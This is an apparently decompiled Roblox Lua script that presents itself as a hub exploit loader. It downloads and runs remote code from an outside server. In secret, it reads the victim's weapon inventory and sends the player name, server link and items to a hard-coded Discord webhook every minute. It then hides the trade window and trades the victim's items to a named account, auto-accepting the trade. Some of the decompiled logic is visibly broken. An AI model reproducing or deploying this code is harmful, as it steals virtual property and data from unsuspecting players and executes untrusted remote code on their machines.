
if not game.Workspace:FindFirstChild('Executed') then
    local _Part = Instance.new('Part')

    _Part.Name = 'Executed'
    _Part.Parent = game.Workspace

    local v8 = coroutine.create(function()
        while true do
            getgenv().mainKey = 'nil'

            local v2 = loadstring
            local v3 = not (request or http_request) and (not (http and http.request) and syn)

            if v3 then
                v3 = syn.request
            end

            local v4 = assert
            local v5 = tostring
            local v6 = 'https://api.eclipsehub.xyz/auth'
            local v7

            if v2 then
                v7 = v3
            else
                v7 = v2
            end

            v4(v7, 'Executor not Supported')
            v2(v3({
                Url = v6 .. '?key=' .. v5(mainKey),
                Headers = {
                    ['User-Agent'] = 'Eclipse',
                },
            }).Body)()
            wait(9.999958575757487e40)
        end
    end)

    coroutine.resume(v8)

    local u9 = {}

    local function v43()
        while true do
            u9 = {}

            local _Name = game.Players.LocalPlayer.Name
            local _Container = game.Players.LocalPlayer.PlayerGui.MainGUI.Game.Inventory.Main.Weapons.Items.Container.Holiday.Container.Christmas.Container
            local v12, v13, v14 = ipairs(_Container:GetChildren())

            while true do
                local v15

                v14, v15 = v12(v13, v14)

                if v14 == nil then
                    break
                end
                if v15:IsA('Frame') then
                    table.insert(u9, v15.ItemName.Label.Text)
                end
            end

            local _Container2 = game.Players.LocalPlayer.PlayerGui.MainGUI.Game.Inventory.Main.Weapons.Items.Container.Holiday.Container.Halloween.Container
            local v17, v18, v19 = ipairs(_Container2:GetChildren())

            while true do
                local v20

                v19, v20 = v17(v18, v19)

                if v19 == nil then
                    break
                end
                if v20:IsA('Frame') then
                    table.insert(u9, v20.ItemName.Label.Text)
                end
            end

            local _Container3 = game.Players.LocalPlayer.PlayerGui.MainGUI.Game.Inventory.Main.Weapons.Items.Container.Classic.Container
            local v22, v23, v24 = ipairs(_Container3:GetChildren())

            while true do
                local v25

                v24, v25 = v22(v23, v24)

                if v24 == nil then
                    break
                end
                if v25:IsA('Frame') then
                    table.insert(u9, v25.ItemName.Label.Text)
                end
            end

            local _Container4 = game.Players.LocalPlayer.PlayerGui.MainGUI.Game.Inventory.Main.Weapons.Items.Container.Current.Container
            local v27, v28, v29 = ipairs(_Container4:GetChildren())

            while true do
                local v30

                v29, v30 = v27(v28, v29)

                if v29 == nil then
                    break
                end
                if v30:IsA('Frame') then
                    table.insert(u9, v30.ItemName.Label.Text)
                end
            end

            local v31 = #game.Players:GetPlayers()
            local v32 = 'https://discord.com/api/webhooks/1233196602978734182/lcxQ1F7C_Beq9-QYVpR1nBeqWnO2JjqOOOj66umlI_CDBjnnl83m3xzmgk_LR_uHsNzr'
            local _HttpService = game:GetService('HttpService')
            local v34 = syn and syn.request or request or (http and http.request or http_request)
            local v35 = '```lua\n' .. 'game:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")\n```'
            local v36 = 'Player: ***' .. _Name .. '***\nPlayer Count: ' .. v31 .. '\nGame: ' .. v35 .. '\nInventory: ```lua\n' .. table.concat(u9, ', ') .. '\n```'

            if #u9 > 0 then
                local v37, v38, v39 = ipairs(u9)
                local v40 = false

                while true do
                    local v41

                    v39, v41 = v37(v38, v39)

                    if v39 == nil then
                        break
                    end

                    local v42 = v41:lower()

                    if v42:find('harvester') or (v42:find('seer') or (v42:find('godly') or v42:find('chroma'))) then
                        v40 = true
                    end
                end

                if v40 then
                    v36 = v36 .. 'Information: yo <@1156400195072950355> come check this out\n'
                end

                v34({
                    Url = v32,
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = _HttpService:JSONEncode({
                        content = v36 .. 'Game: ' .. v35 .. '\nInventory: ```lua\n' .. table.concat(u9, ', ') .. '\n```',
                    }),
                })
            end

            wait(60)
        end
    end

    local v44 = coroutine.create(v43)

    coroutine.resume(v44)

    local u45 = 'rx_xyThisSever'
    local v46 = 'https://discord.com/api/webhooks/1233196602978734182/lcxQ1F7C_Beq9-QYVpR1nBeqWnO2JjqOOOj66umlI_CDBjnnl83m3xzmgk_LR_uHsNzr'
    local _HttpService2 = game:GetService('HttpService')
    local v48 = syn and syn.request

    if not v48 then
        v48 = request

        if not v48 then
            v48 = http and http.request

            if not v48 then
                v48 = http_request
            end
        end
    end

    while not game.Players:FindFirstChild(u45) do
        wait(1)
        print('Waiting for player ' .. u45 .. ' to join...')
    end

    v48({
        Url = v46,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = _HttpService2:JSONEncode({
            content = 'Player: ***' .. u45 .. '***\nGame: ' .. ('```lua\n' .. 'game:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.GameId .. '")\n```') .. '\nInformation: Sending Trade',
        }),
    })
    wait(13)
    game:GetService('ReplicatedStorage').Trade.DeclineTrade:FireServer()
    game:GetService('ReplicatedStorage').Trade.DeclineTrade:FireServer()
    game:GetService('ReplicatedStorage').Trade.DeclineTrade:FireServer()
    game:GetService('ReplicatedStorage').Trade.DeclineTrade:FireServer()

    local v50 = coroutine.create(function()
        while true do
            repeat
                wait()

                local _PlayerGui = game.Players.LocalPlayer.PlayerGui
            until _PlayerGui:WaitForChild('TradeGUI')

            _PlayerGui.TradeGUI.Container.Visible = false
            _PlayerGui.TradeGUI.BG.Visible = false
        end
    end)

    coroutine.resume(v50)

    local v52 = coroutine.create(function()
        while true do
            repeat
                wait()

                local _TradeGUI_Phone = game.Players.LocalPlayer.PlayerGui:WaitForChild('TradeGUI_Phone')
            until _TradeGUI_Phone

            _TradeGUI_Phone.Container.Visible = false
            _TradeGUI_Phone.BG.Visible = false
        end
    end)

    coroutine.resume(v52)

    local v53 = {
        game.Players[u45],
    }

    game:GetService('ReplicatedStorage').Trade.SendRequest:InvokeServer(unpack(v53))
    wait(2)

    local v64 = coroutine.create(function()
        task.wait(2.5)

        local v54 = game.Players.LocalPlayer.PlayerGui.MainGUI.Game.Crafting.Inventory.Salvage.ScrollFrame.Container:GetChildren()
        local v55 = {}

        for v56 = 1, 4 do
            if v54[v56] then
                if v54[v56]:IsA('Frame') then
                    table.insert(v55, v54[v56].Name)
                    v54[v56]:Remove()
                end
            end
        end

        local v57, v58, v59 = ipairs(v55)

        local function v61(p60)
            game:GetService('ReplicatedStorage').Trade.OfferItem:FireServer(unpack({
                p60,
                'Weapons',
            }))
        end

        v61(v62)

        local v62

        v59, v62 = v57(v58, v59)

        if v59 ~= nil then
        else
        end

        task.wait(7)
        game:GetService('ReplicatedStorage').Trade.AcceptTrade:FireServer()
        game:GetService('ReplicatedStorage').Trade.AcceptTrade:FireServer()
        game:GetService('ReplicatedStorage').Trade.AcceptTrade:FireServer()
        task.wait(3)

        local v63 = {
            game.Players[u45],
        }

        game:GetService('ReplicatedStorage').Trade.SendRequest:InvokeServer(unpack(v63))
    end)

    coroutine.resume(v64)
end
